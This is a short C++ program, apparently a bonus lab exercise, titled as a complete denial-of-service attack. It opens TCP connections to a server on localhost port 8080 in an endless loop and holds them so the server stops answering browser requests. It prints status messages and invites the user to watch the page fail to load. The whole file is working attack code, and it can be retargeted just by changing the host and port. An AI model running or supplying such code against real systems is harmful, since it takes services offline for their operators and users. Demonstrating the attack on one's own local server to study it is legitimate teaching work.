// crash_server.cpp - Bonus: Complete Denial-of-Service (Blocks Browser Completely)
#include <chrono>
#include <iostream>
#include <thread>
#include <vector>
#include "net.hpp"

int main() {
    try {
        net::Runtime runtime;
        std::vector<net::Socket> held_sockets;

        std::cout << "Starting continuous DoS attack on 127.0.0.1:8080...\n";
        std::cout << "Now go to your browser and refresh http://localhost:8080/ (It will NOT load!)\n";

        while (true) {
            try {
                held_sockets.push_back(net::tcp_connect("127.0.0.1", "8080"));
                std::cout << "Active held connections: " << held_sockets.size() << "\n";
            } catch (...) {
                std::this_thread::sleep_for(std::chrono::milliseconds(50));
                if (held_sockets.size() > 100) {
                    held_sockets.erase(held_sockets.begin(), held_sockets.begin() + 20);
                }
            }
        }
    } catch (const std::exception& e) {
        std::cerr << "Error: " << e.what() << "\n";
    }
    return 0;
}